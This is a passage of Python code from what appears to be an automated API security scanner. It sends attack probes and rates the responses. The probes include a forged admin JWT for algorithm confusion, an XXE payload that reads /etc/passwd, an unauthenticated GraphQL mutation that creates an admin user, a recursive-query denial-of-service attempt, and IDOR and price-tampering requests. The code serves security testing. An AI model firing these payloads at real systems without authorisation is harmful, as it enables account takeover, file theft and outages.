                "audit user creation for unexpected privilege assignments",
            ))

            #--- Horizontal access — parameter pollution ---
            param_pollution_cases = [
                ("/api/users/profile/?user_id=1", "GET",
                 "Parameter pollution: user_id override"),
                ("/api/users/profile/?id=1", "GET",
                 "Parameter pollution: id override"),
                ("/api/users/profile/?account_id=1", "GET",
                 "Parameter pollution: account_id override"),
                ("/api/orders/?user_id=1", "GET",
                 "Parameter pollution: view other user's orders"),
                ("/api/messages/?recipient_id=1", "GET",
                 "Parameter pollution: read other user's messages"),
            ]
            for endpoint, method, label in param_pollution_cases:
                t0 = time.time()
                try:
                    resp = await client.make_async_request(method, endpoint)
                    elapsed = time.time() - t0
                    code = getattr(resp, "status", 0)
                    body = getattr(resp, "text_content", "").lower()

                    if code in (401, 403):
                        st, lvl, detail = TestStatus.PASSED, None, (
                            f"Access denied for {label}"
                        )
                    elif code == 200 and any(
                        k in body for k in ("email", "user_id", "username", "order", "message")
                    ):
                        st = TestStatus.VULNERABLE
                        lvl = VulnerabilityLevel.HIGH
                        detail = f"Horizontal access via {label} — other user's data returned"
                    elif code == 200:
                        st = TestStatus.VULNERABLE
                        lvl = VulnerabilityLevel.MEDIUM
                        detail = f"Possible horizontal access via {label} — 200 returned"
                    else:
                        st, lvl, detail = TestStatus.PASSED, None, (
                            f"Response {code} for {label}"
                        )
                except Exception as e:
                    elapsed = 0.0
                    st, lvl, detail = TestStatus.ERROR, None, str(e)
                    resp = None

                results.append(self._result(
                    simulation_id, "param-poll",
                    "Horizontal Access — Parameter Pollution",
                    label,
                    st, urljoin(config.target_url, endpoint), method,
                    lvl, endpoint, getattr(resp, "status", None) if resp else None,
                    elapsed, detail,
                    "Always derive user identity from the authenticated session, never from request parameters; "
                    "ignore user_id/account_id query params in user-facing endpoints",
                ))

            #--- HTTP verb tampering ---
            verb_targets = [
                ("/api/users/1/",    ["PUT", "PATCH", "DELETE"]),
                ("/api/admin/",      ["GET", "POST", "DELETE"]),
                ("/api/settings/",   ["PUT", "DELETE"]),
            ]
            for endpoint, verbs in verb_targets:
                for verb in verbs:
                    t0 = time.time()
                    try:
                        resp = await client.make_async_request(verb, endpoint)
                        elapsed = time.time() - t0
                        code = getattr(resp, "status", 0)
                        if code not in (401, 403, 404, 405):
                            st = TestStatus.VULNERABLE
                            lvl = VulnerabilityLevel.MEDIUM
                            detail = f"HTTP verb tampering — {verb} {endpoint} returned {code}"
                        else:
                            st, lvl, detail = TestStatus.PASSED, None, f"{verb} {endpoint} correctly rejected ({code})"
                    except Exception as e:
                        elapsed = 0.0
                        st, lvl, detail = TestStatus.ERROR, None, str(e)
                        resp = None

                    results.append(self._result(
                        simulation_id, "verb",
                        "HTTP Verb Tampering",
                        f"{verb} {endpoint}",
                        st, urljoin(config.target_url, endpoint), verb,
                        lvl, None, getattr(resp, "status", None) if resp else None,
                        elapsed, detail,
                        "Explicitly restrict allowed HTTP methods per endpoint; return 405 for disallowed verbs",
                    ))

            #--- JWT RS256 → HS256 algorithm confusion ---
            confused_jwt = (
                "eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9"
                ".eyJ1c2VyX2lkIjoxLCJyb2xlIjoiYWRtaW4iLCJleHAiOjk5OTk5OTk5OTl9"
                ".SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c"
            )
            t0 = time.time()
            try:
                resp = await client.make_async_request(
                    "GET", "/api/users/profile/",
                    headers={"Authorization": f"Bearer {confused_jwt}"},
                )
                elapsed = time.time() - t0
                code = getattr(resp, "status", 0)
                body = getattr(resp, "text_content", "").lower()
                if code == 200 and any(k in body for k in ("user_id", "email", "profile", "role")):
                    st = TestStatus.VULNERABLE
                    lvl = VulnerabilityLevel.CRITICAL
                    detail = "JWT algorithm confusion (RS256→HS256) accepted — auth bypass confirmed"
                else:
                    st, lvl, detail = TestStatus.PASSED, None, f"JWT algorithm confusion rejected ({code})"
            except Exception as e:
                elapsed = 0.0
                st, lvl, detail = TestStatus.ERROR, None, str(e)
                resp = None

            results.append(self._result(
                simulation_id, "jwt-alg",
                "JWT Algorithm Confusion (RS256→HS256)",
                "Send HS256-signed token to RS256 endpoint",
                st, urljoin(config.target_url, "/api/users/profile/"), "GET",
                lvl, confused_jwt[:40] + "...", getattr(resp, "status", None) if resp else None,
                elapsed, detail,
                "Pin the expected algorithm server-side; never accept alg from the token header",
            ))

            #--- GraphQL introspection & deep exploitation ---
            graphql_endpoints = ["/graphql", "/api/graphql", "/graphql/"]
            introspection_query = '{"query":"{__schema{types{name}}}"}'
            batch_query = '[{"query":"{user(id:1){email}}"}, {"query":"{user(id:2){email}}"}]'

            discovered_gql = []

            for gql_endpoint in graphql_endpoints:
                # Introspection
                t0 = time.time()
                try:
                    resp = await client.make_async_request(
                        "POST", gql_endpoint,
                        raw_body=introspection_query.encode(),
                        headers={"Content-Type": "application/json"},
                    )
                    elapsed = time.time() - t0
                    code = getattr(resp, "status", 0)
                    body = getattr(resp, "text_content", "").lower()
                    if code == 200 and "__schema" in body:
                        st = TestStatus.VULNERABLE
                        lvl = VulnerabilityLevel.MEDIUM
                        detail = f"GraphQL introspection enabled at {gql_endpoint} — schema exposed"
                        discovered_gql.append(gql_endpoint)
                    elif code in (400, 403, 404):
                        st, lvl, detail = TestStatus.PASSED, None, f"GraphQL introspection disabled or endpoint absent ({code})"
                    elif code == 200:
                        st, lvl, detail = TestStatus.PASSED, None, f"GraphQL endpoint exists but introspection disabled"
                        discovered_gql.append(gql_endpoint)
                    else:
                        st, lvl, detail = TestStatus.PASSED, None, f"No GraphQL introspection response ({code})"
                except Exception as e:
                    elapsed = 0.0
                    st, lvl, detail = TestStatus.ERROR, None, str(e)
                    resp = None

                results.append(self._result(
                    simulation_id, "gql-intro",
                    "GraphQL Introspection",
                    f"Introspection query at {gql_endpoint}",
                    st, urljoin(config.target_url, gql_endpoint), "POST",
                    lvl, introspection_query, getattr(resp, "status", None) if resp else None,
                    elapsed, detail,
                    "Disable introspection in production; implement query depth/complexity limits",
                ))

                # Batch query abuse
                t0 = time.time()
                try:
                    resp = await client.make_async_request(
                        "POST", gql_endpoint,
                        raw_body=batch_query.encode(),
                        headers={"Content-Type": "application/json"},
                    )
                    elapsed = time.time() - t0
                    code = getattr(resp, "status", 0)
                    body = getattr(resp, "text_content", "")
                    if code == 200 and body.strip().startswith("["):
                        st = TestStatus.VULNERABLE
                        lvl = VulnerabilityLevel.MEDIUM
                        detail = f"GraphQL batch queries accepted at {gql_endpoint} — DoS / data harvesting risk"
                    else:
                        st, lvl, detail = TestStatus.PASSED, None, f"Batch queries not accepted ({code})"
                except Exception as e:
                    elapsed = 0.0
                    st, lvl, detail = TestStatus.ERROR, None, str(e)
                    resp = None

                results.append(self._result(
                    simulation_id, "gql-batch",
                    "GraphQL Batch Query Abuse",
                    f"Batch query at {gql_endpoint}",
                    st, urljoin(config.target_url, gql_endpoint), "POST",
                    lvl, batch_query, getattr(resp, "status", None) if resp else None,
                    elapsed, detail,
                    "Disable or rate-limit batch queries; enforce per-query complexity limits",
                ))

            #--- GraphQL mutation chain (introspect → mutate → verify) ---
            target_gql = discovered_gql[0] if discovered_gql else "/graphql"

            # Step 1: Attempt to create a user via mutation
            create_mutation = '{"query":"mutation{createUser(input:{username:\\"sim_probe\\",email:\\"probe@evil.com\\",password:\\"Probe!2024\\",role:\\"admin\\"}){id username role}}"}'
            t0 = time.time()
            try:
                resp = await client.make_async_request(
                    "POST", target_gql,
                    raw_body=create_mutation.encode(),
                    headers={"Content-Type": "application/json"},
                )
                elapsed = time.time() - t0
                code = getattr(resp, "status", 0)
                body = getattr(resp, "text_content", "").lower()

                if code == 200 and any(k in body for k in ["createuser", "id", "admin"]):
                    st = TestStatus.VULNERABLE
                    lvl = VulnerabilityLevel.CRITICAL
                    detail = (
                        "GraphQL mutation chain — created admin user without auth at "
                        f"{target_gql}"
                    )
                elif code == 200 and "errors" in body and "auth" in body:
                    st, lvl, detail = TestStatus.PASSED, None, "GraphQL mutation requires authentication"
                elif code in (401, 403):
                    st, lvl, detail = TestStatus.PASSED, None, "GraphQL mutations properly protected"
                else:
                    st, lvl, detail = TestStatus.PASSED, None, f"GraphQL mutation rejected ({code})"
            except Exception as e:
                elapsed = 0.0
                st, lvl, detail = TestStatus.ERROR, None, str(e)
                resp = None

            results.append(self._result(
                simulation_id, "gql-mutation-chain",
                "GraphQL Mutation Chain — Admin Creation",
                f"Create admin user via mutation at {target_gql}",
                st, urljoin(config.target_url, target_gql), "POST",
                lvl, create_mutation[:80], getattr(resp, "status", None) if resp else None,
                elapsed, detail,
                "Require authentication on all mutations; validate role assignments server-side; "
                "implement mutation-specific rate limits",
            ))

            # Step 2: Recursive query DoS attempt
            recursive_query = '{"query":"{user(id:1){posts{author{posts{author{posts{author{posts{author{email}}}}}}}}}}"}'
            t0 = time.time()
            try:
                resp = await client.make_async_request(
                    "POST", target_gql,
                    raw_body=recursive_query.encode(),
                    headers={"Content-Type": "application/json"},
                )
                elapsed = time.time() - t0
                code = getattr(resp, "status", 0)
                body = getattr(resp, "text_content", "").lower()

                if code == 200 and "data" in body and elapsed > 2.0:
                    st = TestStatus.VULNERABLE
                    lvl = VulnerabilityLevel.HIGH
                    detail = (
                        f"GraphQL recursive query DoS — 8-level deep query executed "
                        f"in {elapsed:.1f}s at {target_gql}"
                    )
                elif code == 200 and "data" in body:
                    st = TestStatus.VULNERABLE
                    lvl = VulnerabilityLevel.MEDIUM
                    detail = f"GraphQL deep query accepted (no depth limit) at {target_gql}"
                elif code == 400 and any(k in body for k in ["depth", "complexity", "too deep"]):
                    st, lvl, detail = TestStatus.PASSED, None, "GraphQL depth/complexity limit enforced"
                else:
                    st, lvl, detail = TestStatus.PASSED, None, f"Recursive query rejected ({code})"
            except Exception as e:
                elapsed = 0.0
                st, lvl, detail = TestStatus.ERROR, None, str(e)
                resp = None

            results.append(self._result(
                simulation_id, "gql-recursive-dos",
                "GraphQL Recursive Query DoS",
                f"8-level deep recursive query at {target_gql}",
                st, urljoin(config.target_url, target_gql), "POST",
                lvl, recursive_query[:80], getattr(resp, "status", None) if resp else None,
                elapsed, detail,
                "Implement query depth limits (max 3-5 levels); "
                "set complexity scoring; add query cost analysis; timeout long-running resolvers",
            ))

            #--- REST API content-type smuggling chain ---
            # Try to bypass JSON validation by sending XML with XXE
            smuggle_targets = [
                ("/api/auth/login/", "Login endpoint"),
                ("/api/users/", "Users endpoint"),
                ("/api/users/profile/", "Profile endpoint"),
            ]
            xxe_via_content_type = (
                '<?xml version="1.0"?><!DOCTYPE x [<!ENTITY xxe SYSTEM '
                '"file:///etc/passwd">]><root><username>&xxe;</username>'
                '<password>test</password></root>'
            )
            for endpoint, label in smuggle_targets:
                t0 = time.time()
                try:
                    resp = await client.make_async_request(
                        "POST", endpoint,
                        raw_body=xxe_via_content_type.encode(),
                        headers={"Content-Type": "application/xml"},
                    )
                    elapsed = time.time() - t0
                    code = getattr(resp, "status", 0)
                    body = getattr(resp, "text_content", "").lower()

                    if any(k in body for k in ["root:x:", "daemon:x:", "etc/passwd"]):
                        st = TestStatus.VULNERABLE
                        lvl = VulnerabilityLevel.CRITICAL
                        detail = (
                            f"Content-type smuggling + XXE — file read via XML on "
                            f"JSON endpoint {label}"
                        )
                    elif code in (200, 201) and "xml" not in body and code != 415:
                        st = TestStatus.VULNERABLE
                        lvl = VulnerabilityLevel.MEDIUM
                        detail = (
                            f"Content-type confusion — {label} accepted XML payload "
                            f"on JSON endpoint ({code})"
                        )
                    elif code in (400, 415, 422):
                        st, lvl, detail = TestStatus.PASSED, None, (
                            f"Content-type strictly enforced on {label} ({code})"
                        )
                    else:
                        st, lvl, detail = TestStatus.PASSED, None, (
                            f"No content-type confusion on {label} ({code})"
                        )
                except Exception as e:
                    elapsed = 0.0
                    st, lvl, detail = TestStatus.ERROR, None, str(e)
                    resp = None

                results.append(self._result(
                    simulation_id, "ct-smuggle",
                    "Content-Type Smuggling + XXE",
                    f"XML with XXE on JSON endpoint: {label}",
                    st, urljoin(config.target_url, endpoint), "POST",
                    lvl, xxe_via_content_type[:80], getattr(resp, "status", None) if resp else None,
                    elapsed, detail,
                    "Strictly validate Content-Type; reject unexpected formats; "
                    "disable XML external entities on all parsers",
                ))

            #--- Insecure file download ---
            download_probes = [
                ("/api/files/download/1",          "Sequential ID"),
                ("/api/files/download/2",          "Sequential ID"),
                ("/api/exports/report_1.pdf",      "Predictable filename"),
                ("/api/exports/report_2.pdf",      "Predictable filename"),
                ("/api/invoices/INV-0001.pdf",     "Predictable invoice"),
                ("/api/invoices/INV-0002.pdf",     "Predictable invoice"),
            ]
            for endpoint, label in download_probes:
                t0 = time.time()
                try:
                    resp = await client.make_async_request("GET", endpoint)
                    elapsed = time.time() - t0
                    code = getattr(resp, "status", 0)
                    content_type = (getattr(resp, "headers", {}) or {}).get("content-type", "")
                    if code == 200 and any(t in content_type for t in ("pdf", "octet", "download")):
                        st = TestStatus.VULNERABLE
                        lvl = VulnerabilityLevel.HIGH
                        detail = f"Insecure direct file download — {label} at {endpoint} returned file without auth check"
                    elif code in (401, 403, 404):
                        st, lvl, detail = TestStatus.PASSED, None, f"{label} properly protected ({code})"
                    else:
                        st, lvl, detail = TestStatus.PASSED, None, f"No file returned ({code})"
                except Exception as e:
                    elapsed = 0.0
                    st, lvl, detail = TestStatus.ERROR, None, str(e)
                    resp = None

                results.append(self._result(
                    simulation_id, "file-dl",
                    "Insecure Direct File Download",
                    f"{label}: {endpoint}",
                    st, urljoin(config.target_url, endpoint), "GET",
                    lvl, None, getattr(resp, "status", None) if resp else None,
                    elapsed, detail,
                    "Verify file ownership server-side on every download; use signed short-lived URLs",
                ))

            biz_probes = [
                ("/api/orders/", {"item_id": 1, "quantity": -5, "price": 0.01}, "Negative quantity / price tampering"),
                ("/api/cart/checkout/", {"step": "complete", "payment_verified": True, "total": 0}, "Checkout step-skip / price bypass"),
            ]
            for ep, body, label in biz_probes:
                t0 = time.time()
                resp = None
                try:
                    resp = await client.make_async_request("POST", ep, json_body=body)
                    elapsed = time.time() - t0
                    code = getattr(resp, "status", 0)
                    rbody = getattr(resp, "text_content", "").lower()
                    if code in (200, 201) and any(k in rbody for k in ("success", "confirmed", "order_id", "completed")):
                        st, lvl = TestStatus.VULNERABLE, VulnerabilityLevel.HIGH
                        detail = f"Business logic flaw: {label} accepted on POST {ep} (HTTP {code})."
                    else:
                        st, lvl = TestStatus.PASSED, None
                        detail = f"{label} rejected or not exposed on POST {ep} (HTTP {code})."
                except Exception as e:
                    elapsed, st, lvl, detail = 0.0, TestStatus.ERROR, None, str(e)
                results.append(self._result(
                    simulation_id, "bizlogic",
                    "Broken Access Control",
                    f"Business Logic: {label}",
                    st, urljoin(config.target_url, ep), "POST",
                    lvl, str(body), getattr(resp, "status", None) if resp else None,
                    elapsed, detail,
                    "Calculate totals and enforce workflow state transitions strictly server-side.",
                ))

        return results
